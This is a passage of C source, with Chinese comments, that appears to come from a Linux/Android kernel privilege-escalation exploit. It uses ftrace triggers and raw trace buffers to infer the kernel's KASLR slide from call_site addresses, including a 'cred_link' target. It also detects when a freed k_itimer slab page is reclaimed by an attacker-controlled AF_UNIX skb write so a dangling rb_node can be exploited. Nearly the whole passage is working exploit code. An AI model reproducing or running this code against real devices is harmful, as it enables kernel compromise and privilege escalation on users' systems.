    trigger_cmd("disable_event:kmem:mm_page_free\n");
    trigger_cmd("disable_event:kmem:mm_page_alloc\n");
    /* 若这一轮的启用是靠 set_event 总开关硬开的，trigger 撤回不会影响它，
     * 必须直接写 enable=0，否则页事件留在环里持续刷记录。 */
    write_file(TRACE "/events/kmem/mm_page_alloc/enable", "0\n");
    write_file(TRACE "/events/kmem/mm_page_free/enable", "0\n");
    write_file(TRACE "/set_event", "!kmem:mm_page_alloc\n");
    write_file(TRACE "/set_event", "!kmem:mm_page_free\n");
    kick_rss();
    trigger_cmd("!disable_event:kmem:mm_page_free\n");
    trigger_cmd("!disable_event:kmem:mm_page_alloc\n");
    write_file(TRACE "/events/filemap/mm_filemap_add_to_page_cache/enable", "0\n");
    write_file(TRACE "/buffer_size_kb", "7\n");
}
static void disarm_all(void)
{
    write_file(TRACE "/tracing_on", "0\n");
    /* rss_stat 需保持开启，下面的 disable_event trigger 才会被 kick 触发 */
    write_file(TRACE "/events/kmem/rss_stat/enable", "1\n");
    trigger_cmd("!enable_event:kmem:kmem_cache_alloc\n");
    trigger_cmd("!enable_event:kmem:kmem_cache_free\n");
    trigger_cmd("!enable_event:kmem:mm_page_alloc\n");
    trigger_cmd("!enable_event:kmem:mm_page_free\n");
    trigger_cmd("disable_event:kmem:kmem_cache_alloc\n");
    trigger_cmd("disable_event:kmem:kmem_cache_free\n");
    trigger_cmd("disable_event:kmem:mm_page_alloc\n");
    trigger_cmd("disable_event:kmem:mm_page_free\n");
    kick_rss();
    trigger_cmd("!disable_event:kmem:kmem_cache_alloc\n");
    trigger_cmd("!disable_event:kmem:kmem_cache_free\n");
    trigger_cmd("!disable_event:kmem:mm_page_alloc\n");
    trigger_cmd("!disable_event:kmem:mm_page_free\n");
    /* 直接写 enable=0 兜底 */
    write_file(TRACE "/events/kmem/kmem_cache_alloc/enable", "0\n");
    write_file(TRACE "/events/kmem/kmem_cache_free/enable", "0\n");
    write_file(TRACE "/events/kmem/mm_page_alloc/enable", "0\n");
    write_file(TRACE "/events/kmem/mm_page_free/enable", "0\n");
    write_file(TRACE "/events/kmem/rss_stat/enable", "0\n");
    write_file(TRACE "/events/filemap/mm_filemap_add_to_page_cache/enable", "0\n");
    write_file(TRACE "/buffer_size_kb", "7\n");
}

static int cpu_count(void)
{
    char buf[128] = {0}, *p;
    int fd, n = 0;
    ssize_t got;
    fd = open("/sys/devices/system/cpu/present", O_RDONLY | O_CLOEXEC);
    if (fd < 0) return 8;
    got = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (got <= 0) return 8;
    for (p = buf; *p; ) {
        int v = 0;
        if (*p < '0' || *p > '9') { p++; continue; }
        while (*p >= '0' && *p <= '9') v = v * 10 + (*p++ - '0');
        if (v + 1 > n) n = v + 1;
    }
    return n < 1 ? 8 : (n > 16 ? 16 : n);
}
static int pin_cpu(int cpu)
{
    cpu_set_t set;
    CPU_ZERO(&set); CPU_SET(cpu, &set);
    return sched_setaffinity(0, sizeof(set), &set);
}

/* 内核虚拟地址 -> 物理页帧号。page_offset 必须是本次启动实测值，
 * 否则 PFN 全错，回填命中判定必然失败（这正是校准 B 存在的意义）。 */
static uint64_t object_pfn(uint64_t ptr)
{ return ((ptr & ~UINT64_C(0xfff)) - P.page_offset) >> 12; }

/* 兼容 "pfn=0x1a2b" 与 "pfn=1a2b" 两种内核/ROM 打印格式。
 * 这里用 strstr("pfn=") + %llx 解析，不强制 0x 前缀：
 * 只认 "pfn=0x" 会在不打印 0x 的内核上整批漏掉。 */
static uint64_t parse_pfn(const char *line)
{
    const char *p = strstr(line, "pfn=");
    char *end = NULL;
    uint64_t v;
    if (!p) return UINT64_MAX;
    p += 4;
    if (p[0] == '0' && (p[1] == 'x' || p[1] == 'X')) p += 2;
    v = strtoull(p, &end, 16);
    if (end == p) return UINT64_MAX;
    return v;
}

/* 解析文本 trace 行首的 "comm-pid"。
 *
 * mm_page_alloc 的 print fmt 只有 page/pfn/order/migratetype/gfp_flags，
 * 没有 pid 字段；进程身份只在每条记录的公共头里：
 *
 *     98260-7306  [000] d.h1  1234.567890: mm_page_alloc: page=... pfn=...
 *
 * comm 里允许出现 '-'（"kworker/0:1-123"），所以找「'-' 后面连续数字、
 * 且数字之后是空格/'['/制表符」的位置，取最后一个。解析不到返回 -1。
 *
 * 为什么要 pid：这个 8KB 页被 kmem_cache_alloc 重新拿走时（同一个
 * k_itimer cache 的下一个 slab），分配记录同样是 order=1 +
 * __GFP_ACCOUNT，跟我们的 skb 数据页一模一样，只看 order/gfp 分不开。
 * 但两者的分配上下文不同：skb 是我们 write() 时同步分配的（pid 等于
 * 主进程），k_itimer 是别的进程/ksoftirqd 分配的。对不上就是「别人先
 * 抢到了」，判成 hit 会让调用方去 reap 一棵已经被别人改写的树。
 */
static int parse_comm_pid(const char *line)
{
    const char *best = NULL, *q;
    for (q = line; *q; q++) {
        const char *r;
        if (*q != '-') continue;
        if (q[1] < '0' || q[1] > '9') continue;
        r = q + 1;
        while (*r >= '0' && *r <= '9') r++;
        if (*r == ' ' || *r == '[' || *r == '\t') best = q;
    }
    return best ? atoi(best + 1) : -1;
}

/* 解析 order= 字段，解析不到返回 -1。
 * mm_page_alloc / mm_page_free 的 print fmt 里都有 order=%u，
 * 但裁剪 ROM 可能整个字段被裁掉，所以「解析不到」必须能和
 * 「order=0」区分开，判据才不会在旧内核上误杀。 */
static int parse_order(const char *line)
{
    const char *p = strstr(line, "order=");
    char *end = NULL;
    long v;
    if (!p) return -1;
    p += 6;
    v = strtol(p, &end, 10);
    if (end == p || v < 0 || v > 31) return -1;
    return (int)v;
}

/* 该行的 gfp 是否带 __GFP_ACCOUNT（0x400000）。
 * 返回 1=带、0=认得出且不带、-1=这行没有可解析的 gfp 字段。
 * 文本 trace 里 gfp 有两种打印形态，都要认：
 *   gfp=0x400cc0            （%pg 的数值回退）
 *   gfp_flags=GFP_KERNEL_ACCOUNT  / GFP_KERNEL|__GFP_ACCOUNT（%pGg/%s） */
static int parse_gfp_account(const char *line)
{
    const char *p = strstr(line, "gfp_flags=");
    if (!p) p = strstr(line, "gfp=");
    if (!p) return -1;
    p = strchr(p, '=');
    if (!p) return -1;
    p++;
    if (p[0] == '0' && (p[1] == 'x' || p[1] == 'X')) {
        char *end = NULL;
        unsigned long long v = strtoull(p, &end, 16);
        if (end == p + 2) return -1;         /* 只有 "0x" 没有数字 */
        return (v & UINT64_C(0x400000)) ? 1 : 0;
    }
    return strstr(p, "ACCOUNT") ? 1 : 0;
}
/* 环里有没有任何一条该事件的记录。
 * 这是唯一可信的「事件在不在记录」判据：enable 回读在某些 ROM 上根本
 * 读不到（SELinux 拒读），读不到不等于没启用，但环里有记录一定等于
 * 在记录 —— trace_seen_free() / trace_seen_alloc() 依赖的正是这个管道。 */
static int trace_count(const char *kind)
{
    int ncpu = cpu_count(), n = 0;
    for (int cpu = 0; cpu < ncpu; cpu++) {
        char path[128], line[768];
        FILE *f;
        snprintf(path, sizeof(path), TRACE "/per_cpu/cpu%d/trace", cpu);
        f = fopen(path, "r");
        if (!f) continue;
        while (fgets(line, sizeof(line), f))
            if (strstr(line, kind)) n++;
        fclose(f);
    }
    return n;
}

/* victim slab 归还 buddy 的判据。
 *
 * 只比 pfn 会有一个假阳性：恰好落在 base 的 order-0 普通页释放，
 * 也会被当成「order-1 slab 已归还」。多比一个 order 就能排除——
 * order-1 slab 整块归还时，mm_page_free 的 order 必然 ≥1。
 *
 * order 字段解析不到时（旧内核/裁剪 ROM）按旧行为放行，不误杀。 */
/* 只读 trace 尾部。
 *
 * 回填的每一轮都要反复问「目标 pfn 被释放了吗 / 被重新分配了吗」，而整份
 * trace 有几十 MB（buffer_size_kb 上万，8 个 CPU）。从头 fgets 一遍要几十
 * 毫秒，这段时间正好够别人的 order-0 分配把刚 free 的 8KB 块劈成两半 ——
 * 劈开之后我们再也拿不回整块，悬垂的 rb_node 读到的是别人的数据。
 *
 * 要看的记录一定是最新的（就在刚才几百微秒内），所以只读尾部；
 * SEEK_END 不被支持（老内核 / trace 被换成别的实现）时退回从头读，
 * 行为与原来一致，只是慢。 */
static FILE *open_trace_tail(const char *path, long tail)
{
    FILE *f = fopen(path, "r");
    int c;
    if (!f) return NULL;
    if (fseek(f, -tail, SEEK_END) != 0) return f;   /* 短于 tail 或不可 seek */
    while ((c = fgetc(f)) != EOF && c != '\n') ;    /* 丢掉被截断的半行 */
    return f;
}

static int trace_seen_free(uint64_t pfn)
{
    int ncpu = cpu_count();
    for (int cpu = 0; cpu < ncpu; cpu++) {
        char path[128], line[768];
        FILE *f;
        snprintf(path, sizeof(path), TRACE "/per_cpu/cpu%d/trace", cpu);
        f = open_trace_tail(path, 262144);
        if (!f) continue;
        while (fgets(line, sizeof(line), f)) {
            int order;
            if (!strstr(line, "mm_page_free:")) continue;
            if (parse_pfn(line) != pfn) continue;
            order = parse_order(line);
            if (order < 0 || order >= 1) { fclose(f); return 1; }
            /* order==0：同一 base 的另一页被单独释放，继续找 */
        }
        fclose(f);
    }
    return 0;
}

/* 回填命中：pfn 对上只说明「这个物理页刚被分配过」，不说明是被我们这
 * 次 8KB write() 分配的。区分方法是看这条记录的两个字段：
 *
 *   order=1 + gfp 带 __GFP_ACCOUNT  —— AF_UNIX 的 skb 数据页，正是我们写的
 *   order=0 + gfp 不带 ACCOUNT      —— 内核自己的 order-0 分配（slab、页表）
 *
 * 后者意味着 8KB 块已经被别人劈开：我们再也拿不回整块，pattern 进不去，
 * 悬垂 rb_node 里是别人的数据，回收僵尸时解引用野指针 —— 在中断上下文
 * 里就是整机 panic。所以它不是「命中」，必须单独报出来。
 *
 * 两个字段都解析不到（裁剪 ROM）时退回老行为：只认 pfn。
 *
 * cpu >= 0 时只扫那一个 CPU：回填写被 pin 在 CPU0，victim 块 free 之后也
 * 只挂在 CPU0 的 pcp 上，能被它服务（或被它劈开）的分配同样只发生在
 * CPU0。扫 8 个 CPU 等于把每次判定的成本乘 8，而判定频率直接决定
 * 「写」占空比 —— 占空比越低，越容易在空档里被人抢走。
 */
static int trace_seen_alloc_on(int cpu, uint64_t pfn, int *out_order,
                               int *out_acct, int *out_foreign)
{
    int ncpu = cpu_count();
    int lo = cpu < 0 ? 0 : cpu;
    int hi = cpu < 0 ? ncpu : cpu + 1;
    int mypid = (int)getpid();
    if (out_foreign) *out_foreign = 0;
    for (int c = lo; c < hi; c++) {
        char path[128], line[768];
        FILE *f;
        snprintf(path, sizeof(path), TRACE "/per_cpu/cpu%d/trace", c);
        f = open_trace_tail(path, 131072);
        if (!f) continue;
        while (fgets(line, sizeof(line), f)) {
            int who;
            if (!strstr(line, "mm_page_alloc:")) continue;
            if (parse_pfn(line) != pfn) continue;
            who = parse_comm_pid(line);
            if (who >= 0 && who != mypid) {
                /* 这一页是别人先拿走的（最常见：同一个 k_itimer cache
                 * 的下一个新 slab，order=1 + __GFP_ACCOUNT，和我们的
                 * skb 数据页长得一模一样）。pattern 一定没进去，不能
                 * 当命中，也不用再等满 8 秒。 */
                if (out_foreign) *out_foreign = 1;
                fclose(f);
                return 0;
            }
            if (out_order) *out_order = parse_order(line);
            if (out_acct)  *out_acct  = parse_gfp_account(line);
            fclose(f);
            return 1;
        }
        fclose(f);
    }
    return 0;
}

/* ==========================================================================
 * raw trace 采集与扫描
 * trace_pipe_raw 里 kmem_cache_alloc 记录的布局：
 *   [i-8]=trace_entry(含 pid@i-4) [i]=call_site [i+8]=ptr
 *   [i+16]=bytes_req [i+24]=bytes_alloc
 * ========================================================================== */
static uint8_t *g_raw;
static size_t   g_rawcap;
static uint8_t *raw_buf(size_t need)
{
    uint8_t *p;
    if (g_rawcap >= need) return g_raw;
    p = realloc(g_raw, need);
    if (!p) return NULL;
    g_raw = p; g_rawcap = need;
    return g_raw;
}
static size_t capture_raw_cpu(int cpu, uint8_t *buf, size_t cap)
{
    char path[128];
    size_t used = 0;
    int fd;
    snprintf(path, sizeof(path), TRACE "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
    if (fd < 0) return 0;
    for (;;) {
        ssize_t n = read(fd, buf + used, cap - used);
        if (n <= 0) break;
        used += (size_t)n;
        if (used + 65536 >= cap) break;
    }
    close(fd);
    return used;
}
static int online_cpus(void)
{
    long n = sysconf(_SC_NPROCESSORS_CONF);
    return (n > 0 && n <= 64) ? (int)n : 1;
}

/* 所有 CPU 的 per_cpu ring buffer 拼进同一个 buffer。
 * 只读 cpu0 是校准 A 之前最大的盲点：进程被调度到别的核时，2048 条记录
 * 全在那边，cpu0 只剩 1/8 —— 正好对上日志里 raw=12288（约 256 条）。 */
static size_t capture_raw_all(uint8_t *buf, size_t cap)
{
    size_t used = 0;
    int n = online_cpus();
    for (int c = 0; c < n && used + 65536 < cap; c++) {
        size_t got = capture_raw_cpu(c, buf + used, cap - used);
        if (got) LOG_V1("[raw] cpu%d=%zu 字节", c, got);
        used += got;
    }
    return used;
}

/* ---- 流式采集：reader 子进程 + pipe + poll ------------------------------
 * 事后一次性读 trace_pipe_raw 是三重赌：
 *   ① tracing_on=0 之后再 open，pipe 可能立刻 EOF（raw=0 就是这么来的）；
 *   ② ring buffer 里的旧记录会被系统噪声从环头覆盖；
 *   ③ trace_pipe_raw 是消费式读，"最新"那一段之外的内容都读不回来。
 *
 * 上游 calib.c 的模型是 `timeout N dd ... trace_pipe_raw` 起多个子进程
 * 边写边读。这里用 fork + pipe + poll 复刻：reader 在 tracing_on=1
 * **之前**就阻塞在 read 上，整个窗口持续把数据排进 pipe，父进程 poll
 * 收集到 buffer，probe 结束时数据已经全在手上了。
 * ========================================================================= */
#define CAP_MAX_CPU 16

struct cap_ctx {
    int      fds[CAP_MAX_CPU];
    pid_t    pids[CAP_MAX_CPU];
    int      n;
    uint8_t *buf;
    size_t   cap;
    size_t   len;
};

static uint64_t mono_ms(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000u + (uint64_t)(ts.tv_nsec / 1000000);
}

/* 子进程：阻塞读 trace_pipe_raw，转发到 pipe。父进程死了写端会 EPIPE，
 * 这个进程随之退出。 */
static void cap_child(const char *path, int wfd)
{
    char tmp[65536];
    int in = open(path, O_RDONLY);
    if (in < 0) _exit(1);
    for (;;) {
        ssize_t got = read(in, tmp, sizeof(tmp));
        if (got < 0) {
            if (errno == EINTR) continue;
            break;
        }
        if (got == 0) break;
        if (write(wfd, tmp, (size_t)got) != got) break;
    }
    close(in);
    _exit(0);
}

static int cap_start(struct cap_ctx *c, uint8_t *buf, size_t cap, int ncpu)
{
    memset(c, 0, sizeof(*c));
    c->buf = buf;
    c->cap = cap;
    for (int cpu = 0; cpu < ncpu && c->n < CAP_MAX_CPU; cpu++) {
        char path[128];
        int pfd[2];
        pid_t pid;
        snprintf(path, sizeof(path), TRACE "/per_cpu/cpu%d/trace_pipe_raw", cpu);
        if (access(path, R_OK)) {
            LOG_V2("[cap] cpu%d 的 trace_pipe_raw 不可读", cpu);
            continue;
        }
        if (pipe(pfd)) continue;
        pid = fork();
        if (pid == 0) {
            set_proc_name("trace");
            close(pfd[0]);
            cap_child(path, pfd[1]);
            _exit(1);
        }
        close(pfd[1]);
        if (pid < 0) { close(pfd[0]); continue; }
        c->fds[c->n] = pfd[0];
        c->pids[c->n] = pid;
        c->n++;
    }
    if (!c->n) {
        LOG_ERR("[cap] 没有可用的 trace_pipe_raw（SELinux 或 ROM 精简节点）");
        return -1;
    }
    LOG_V1("[cap] readers=%d 已在 probe 之前启动", c->n);
    return 0;
}

static void cap_poll(struct cap_ctx *c, uint64_t deadline_ms)
{
    struct pollfd pf[CAP_MAX_CPU];
    while (mono_ms() < deadline_ms && c->len < c->cap) {
        uint64_t remain = deadline_ms - mono_ms();
        int wait_ms = remain > 200u ? 200 : (int)remain;
        int ready, open_cnt = 0;
        for (int i = 0; i < c->n; i++) {
            pf[i].fd = c->fds[i];
            pf[i].events = POLLIN;
            pf[i].revents = 0;
            if (c->fds[i] >= 0) open_cnt++;
        }
        /* 所有 reader 都已退出（open 失败或 pipe 断了），没必要再等到 deadline */
        if (!open_cnt) break;
        ready = poll(pf, (nfds_t)c->n, wait_ms);
        if (ready <= 0) {
            if (ready < 0 && errno != EINTR) break;
            continue;
        }
        for (int i = 0; i < c->n; i++) {
            ssize_t got;
            if (c->fds[i] < 0 || !(pf[i].revents & POLLIN)) continue;
            if (c->cap - c->len < 65536) break;
            got = read(c->fds[i], c->buf + c->len, c->cap - c->len);
            if (got > 0) {
                c->len += (size_t)got;
            } else if (got == 0 || (errno != EINTR && errno != EAGAIN)) {
                close(c->fds[i]);
                c->fds[i] = -1;
            }
        }
    }
}

static void cap_finish(struct cap_ctx *c)
{
    int alive = 0;
    for (int i = 0; i < c->n; i++) {
        int st;
        if (c->fds[i] >= 0) { alive++; close(c->fds[i]); }
        kill(c->pids[i], SIGKILL);
        while (waitpid(c->pids[i], &st, 0) < 0 && errno == EINTR) { }
    }
    LOG_V1("[cap] readers=%d still_open=%d raw=%zu 字节", c->n, alive, c->len);
}

static uint64_t rd_u64(const uint8_t *p) { uint64_t v; memcpy(&v, p, 8); return v; }

static int cmp_u64(const void *a, const void *b)
{
    uint64_t x = *(const uint64_t *)a, y = *(const uint64_t *)b;
    return (x > y) - (x < y);
}

static inline uint16_t rd_u16(const uint8_t *p) { uint16_t v; memcpy(&v, p, 2); return v; }

/* 采集窗口里一条 kmem_cache_alloc 都没命中时，用文本 trace 反证原因：
 *   kmem_cache_alloc=0 且 rss_stat>0 -> 事件被 soft-disable，trigger 未生效
 *   kmem_cache_alloc>0               -> raw 布局或画像 kitimer_size 不匹配
 * 文本 trace 的 call_site 是符号名（do_timer_create+0xa8），比 raw 里的
 * 裸地址直观得多，也是判断「画像对不对」最快的证据。 */
/* trace_pipe_raw 是全消费读：先读 raw，/trace 就只剩几行残留。所以文本
 * trace 必须在 capture_raw_all() **之前**抓下来，失败时再打印。
 * 抓取本身只读，不影响采集。 */
static int  g_ev_done, g_ev_total, g_ev_kmem, g_ev_rss, g_ev_nsamples;
static char g_ev_samples[5][256];

static void snapshot_trace_evidence(void)
{
    static const char *paths[] = { TRACE "/per_cpu/cpu0/trace", TRACE "/trace" };
    g_ev_done = g_ev_total = g_ev_kmem = g_ev_rss = g_ev_nsamples = 0;
    for (int p = 0; p < 2; p++) {
        FILE *f = fopen(paths[p], "r");
        char line[512];
        int total = 0, kmem = 0, rss = 0;
        if (!f) continue;
        while (fgets(line, sizeof(line), f)) {
            size_t n;
            total++;
            if (strstr(line, "rss_stat")) rss++;
            if (!strstr(line, "kmem_cache_alloc")) continue;
            kmem++;
            /* 前 5 条 kmem 样本原文照抄：call_site 是符号名
             * （do_timer_create+0xa8），比 raw 裸地址直观得多，
             * 也是判断画像 timer_link 对不对最快的证据。 */
            if (g_ev_nsamples < 5) {
                n = strlen(line);
                while (n && (line[n - 1] == '\n' || line[n - 1] == '\r'))
                    line[--n] = 0;
                snprintf(g_ev_samples[g_ev_nsamples], sizeof(g_ev_samples[0]),
                         "%s", line);
                g_ev_nsamples++;
            }
        }
        fclose(f);
        if (!total) continue;
        g_ev_total = total;
        g_ev_kmem = kmem;
        g_ev_rss = rss;
        g_ev_done = 1;
        return;
    }
}

static void dump_trace_evidence(void)
{
    if (!g_ev_done) {
        LOG_WARN("[evidence] text trace 也是空的：tracing_on 或 buffer 没建立");
        return;
    }
    for (int i = 0; i < g_ev_nsamples; i++)
        LOG_V1("[evidence] %s", g_ev_samples[i]);
    LOG_WARN("[evidence] text trace 行=%d kmem_cache_alloc=%d rss_stat=%d",
             g_ev_total, g_ev_kmem, g_ev_rss);
    if (!g_ev_kmem && g_ev_rss)
        LOG_WARN("[evidence] 只有 rss_stat：kmem_cache_alloc 处于 soft-disable，"
                 "trigger 在采集窗口内没有生效");
}

/* 失败时的第二个证据：按 event id 精确挑出 kmem_cache_alloc 记录，统计
 * (bytes_req, bytes_alloc) 直方图。最热的那一行若不是画像里的
 * kitimer_size，就说明画像字段与本次内核不匹配，需按这台内核重编 target.h。 */
static int kmem_event_id(const char *name)
{
    char path[192], v[16] = {0};
    int fd;
    ssize_t n;
    snprintf(path, sizeof(path), TRACE "/events/kmem/%s/id", name);
    fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0) return -1;
    n = read(fd, v, sizeof(v) - 1);
    close(fd);
    if (n <= 0) return -1;
    return atoi(v);
}

static void dump_kmem_size_hist(const uint8_t *buf, size_t used)
{
    struct { uint64_t req, alloc; int n; } top[16];
    int ntop = 0, id = kmem_event_id("kmem_cache_alloc");
    memset(top, 0, sizeof(top));
    if (id < 0) {
        LOG_WARN("[evidence] 读不到 kmem_cache_alloc/id，跳过尺寸直方图");
        return;
    }
    for (size_t i = 24; i + 16 < used; i++) {
        uint64_t req, alloc;
        int slot = -1;
        if (rd_u16(buf + i - 24) != (uint16_t)id) continue;
        req = rd_u64(buf + i);
        alloc = rd_u64(buf + i + 8);
        if (req > 8192 || alloc > 8192) continue;
        for (int k = 0; k < ntop; k++)
            if (top[k].req == req && top[k].alloc == alloc) { slot = k; break; }
        if (slot < 0) {
            if (ntop == (int)(sizeof(top) / sizeof(top[0]))) continue;
            slot = ntop++;
            top[slot].req = req;
            top[slot].alloc = alloc;
        }
        top[slot].n++;
    }
    if (!ntop) {
        LOG_WARN("[evidence] raw 里没有 type=%d 的记录：事件其实没记录，"
                 "或 trace_entry 布局与预期不符", id);
        return;
    }
    for (int k = 0; k < ntop; k++)
        LOG_WARN("[evidence] kmem_cache_alloc req=%#" PRIx64
                 " alloc=%#" PRIx64 " x%d%s", top[k].req, top[k].alloc,
                 top[k].n, top[k].req == P.kitimer_size ? "  <= 画像尺寸" : "");
}

/* ---- 反推 slide 候选：完全绕开记录布局 --------------------------------
 * 日志里出现「req=0x8 / alloc=0x100」这种值，说明 buf+i 没对准记录头，
 * 按固定偏移读字段是不可靠的。但 call_site 本身有个强特征：它是内核
 * 地址，高 16 位必为 0xffff，且等于「画像链接地址 + slide」。
 *
 * 于是不做结构体解析，只扫所有 8 字节窗口：凡是高 16 位为 0xffff 的值，
 * 减去画像里的链接期地址；差值为 2 MiB 对齐且落在内核镜像随机窗口
 * （公式窗口）内的算一个候选。
 * 真实的 call_site 会在窗口里出现约 2048 次，错位读出的噪声不会。
 * slide=0 时差值就是 0，所以用 >= 而不是 >，否则正好漏掉这种情况。 */
typedef struct { uint64_t d; unsigned c; } SlideCand;

static void dump_delta_hist(const char *tag, uint64_t *v, size_t n)
{
    SlideCand top[6];
    int ntop = 0;
    size_t i = 0;

    memset(top, 0, sizeof(top));
    if (!n) {
        LOG_WARN("[sites] 相对 %s 没有 2MiB 对齐的候选（窗口内可能根本没有该事件）", tag);
        return;
    }
    qsort(v, n, sizeof(*v), cmp_u64);
    while (i < n) {
        size_t j = i + 1;
        while (j < n && v[j] == v[i]) j++;
        unsigned c = (unsigned)(j - i);
        if (ntop < 6) {
            top[ntop].d = v[i]; top[ntop].c = c; ntop++;
        } else {
            int m = 0;
            for (int k = 1; k < 6; k++) if (top[k].c < top[m].c) m = k;
            if (top[m].c < c) { top[m].d = v[i]; top[m].c = c; }
        }
        i = j;
    }
    for (int a = 0; a < ntop; a++)
        for (int b = a + 1; b < ntop; b++)
            if (top[b].c > top[a].c) {
                SlideCand t = top[a]; top[a] = top[b]; top[b] = t;
            }

    LOG_WARN("[sites] 相对 %s 的 slide 候选（%zu 次命中）：", tag, n);
    for (int k = 0; k < ntop; k++) {
        if (top[k].c < 4) break;
        LOG_WARN("[sites]   slide=%#" PRIx64 "  票数=%u%s", top[k].d, top[k].c,
                 top[k].d == g_slide ? "   <= 当前 g_slide" : "");
    }
}

/* 绝对众数诊断：完全不看画像，只统计 raw 里出现次数最多的内核地址。
 *
 * 为什么需要它：dump_slide_candidates() 的前提是「画像 timer_link 的低
 * 21 位等于真机 call_site 的低 21 位」（slide 是 2 MiB 对齐，低 21 位
 * 不变）。画像一旦错位，候选表就永远是空的，日志只会说「没有候选」，
 * 看不出到底是「没记录」还是「画像不对」。
 *
 * 这里把真实的 top 值原样打出来：2048 条 k_itimer 记录的 call_site 会
 * 以 2048 票登顶，一眼就能看出它的低 21 位和画像差多少。 */
static void dump_top_kernel_values(const uint8_t *buf, size_t used)
{
    enum { SLOTS = 64 };
    static struct { uint64_t v; unsigned c; } t[SLOTS];
    int n = 0;

    if (!buf || used < 64) return;
    memset(t, 0, sizeof(t));
    for (size_t i = 0; i + 8 <= used; i++) {
        uint64_t x;
        int k;
        memcpy(&x, buf + i, 8);
        if ((x >> 48) != 0xffff || x < UINT64_C(0xffffff8000000000))
            continue;
        for (k = 0; k < n; k++)
            if (t[k].v == x) { t[k].c++; break; }
        if (k < n) continue;
        if (n < SLOTS) {
            t[n].v = x; t[n].c = 1; n++;
        } else {
            /* 表满：淘汰票数最少的那个槽（只在它比 1 票还多时才值得，
             * 否则直接丢弃这个新值——噪声本来就只有 1 票） */
            int m = 0;
            for (k = 1; k < SLOTS; k++) if (t[k].c < t[m].c) m = k;
            if (t[m].c == 1) { t[m].v = x; t[m].c = 1; }
        }
    }
    for (int a = 0; a < n; a++)
        for (int b = a + 1; b < n; b++)
            if (t[b].c > t[a].c) { uint64_t v = t[a].v; unsigned c = t[a].c;
                                   t[a].v = t[b].v; t[a].c = t[b].c;
                                   t[b].v = v; t[b].c = c; }
    LOG_WARN("[top] raw 里出现最多的内核地址（%zu 字节，绝对众数，不看画像）：", used);
    for (int k = 0; k < n && k < 8; k++) {
        uint64_t v = t[k].v, d = 0;
        int neg = 0;
        if (t[k].c < 4) break;
        if (v >= P.timer_link) d = v - P.timer_link;
        else { d = P.timer_link - v; neg = 1; }
        LOG_WARN("[top] %#018" PRIx64 " x%u  低21=%#06" PRIx64
                 "（画像=%#06" PRIx64 "）  差=%s%#" PRIx64 "%s",
                 v, t[k].c, v & 0x1FFFFFULL, P.timer_link & 0x1FFFFFULL,
                 neg ? "-" : "", d, (d & 0x1FFFFF) ? "  (未 2MiB 对齐)" : "");
    }
}

static void dump_slide_candidates(const uint8_t *buf, size_t used)
{
    enum { CAP = 16384 };
    static uint64_t dt[CAP], dc[CAP];
    size_t nt = 0, nc = 0, nout = 0, i;
    uint64_t out_lo = 0, out_hi = 0;

    if (!buf || used < 64) return;
    for (i = 0; i + 8 <= used; i++) {
        uint64_t x, d;
        memcpy(&x, buf + i, 8);
        if ((x >> 48) != 0xffff) continue;
        if (P.timer_link && x >= P.timer_link) {
            d = x - P.timer_link;
            if (d & (GK_SZ_2M - 1)) continue;
            if (d >= GK_SLIDE_MIN && d <= GK_SLIDE_MAX) {
                if (nt < CAP) dt[nt++] = d;
            } else if (d < (UINT64_C(1) << 44)) {
                /* 窗口外的 2 MiB 对齐候选单独计数：如果它们才是热点，
                 * 说明这个 site 落在 vmemmap / 模块区，不是 .text 里的
                 * call_site，画像或事件本身有问题。 */
                nout++;
                if (!out_lo || d < out_lo) out_lo = d;
                if (d > out_hi) out_hi = d;
            }
        }
        if (P.cred_link && x >= P.cred_link) {
            d = x - P.cred_link;
            if (slide_in_window(d) && nc < CAP) dc[nc++] = d;
        }
    }
    dump_delta_hist("timer_link", dt, nt);
    dump_delta_hist("cred_link", dc, nc);
    if (nout)
        LOG_WARN("[sites] 窗口外另有 %zu 个 2MiB 对齐候选，范围 [%#" PRIx64
                 ", %#" PRIx64 "]；公式窗口是 [%#" PRIx64 ", %#" PRIx64
                 "]（VA_BITS=%d）。落在 vmemmap 一带说明这些值"
                 "不是 .text 里的 call_site", nout, out_lo, out_hi,
                 (uint64_t)GK_SLIDE_MIN, (uint64_t)GK_SLIDE_MAX,
                 TARGET_VA_BITS);
}

/* -vv：raw 前 256 字节原样抄出来。ring buffer 每页有页头，真正的事件从
 * 某个偏移才开始；盲扫时看不到这段就没法判断布局差了几个字节。 */
static void dump_raw_hex(const uint8_t *buf, size_t used)
{
    size_t n = used < 256 ? used : 256;
    if (g_verbose < 2) return;
    for (size_t i = 0; i < n; i += 16) {
        char line[128];
        int p = snprintf(line, sizeof(line), "%04zx:", i);
        for (size_t j = 0; j < 16 && i + j < n; j++)
            p += snprintf(line + p, sizeof(line) - (size_t)p, " %02x", buf[i + j]);
        LOG_V2("%s", line);
    }
}

/* timer_probe：造一批 CLOCK_THREAD_CPUTIME_ID timer，逼 do_timer_create()
 * 从 posix_timers_cache 连续分配 k_itimer。
 *
 * 注意这个 ROM 的 enable 是靠 rss_stat/trigger 借道打开的（直接写
 * events/kmem/kmem_cache_alloc/enable 返回 EACCES）。trigger 只在
 * rss_stat **命中** 的那一刻执行 enable_event，所以窗口开始前必须
 * kick 到 enable 真正落地（见 wait_event_enabled），窗口内则一次都不
 * 能 kick —— 见下方注释。 */
static int timer_probe(int n, int hold_sec)
{
    struct sigevent ev;
    int made = 0;
    timer_t *ids;

    /* 记录容量自适应：trace_pipe_raw 只保留 ring buffer 里的最新内容，
     * buffer 越小、越早的记录被覆盖得越多。按 48 字节/条 估容量，留
     * 1/4 余量给页头与零星系统分配。 */
    if (g_buffer_kb > 0) {
        int capacity = g_buffer_kb * 1024 / 48;
        int fit = capacity / 4 * 3;
        if (fit < 64) fit = 64;
        if (n > fit) {
            LOG_V1("[timer_probe] buffer %d KB/核 约容 %d 条，n 从 %d 收到 %d",
                   g_buffer_kb, capacity, n, fit);
            n = fit;
        }
    }
    ids = calloc((size_t)(n > 0 ? n : 1), sizeof(*ids));
    if (!ids) return -1;
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    if (pin_cpu(0)) {
        cpu_set_t allowed;
        char mask[128] = "";
        size_t p = 0;
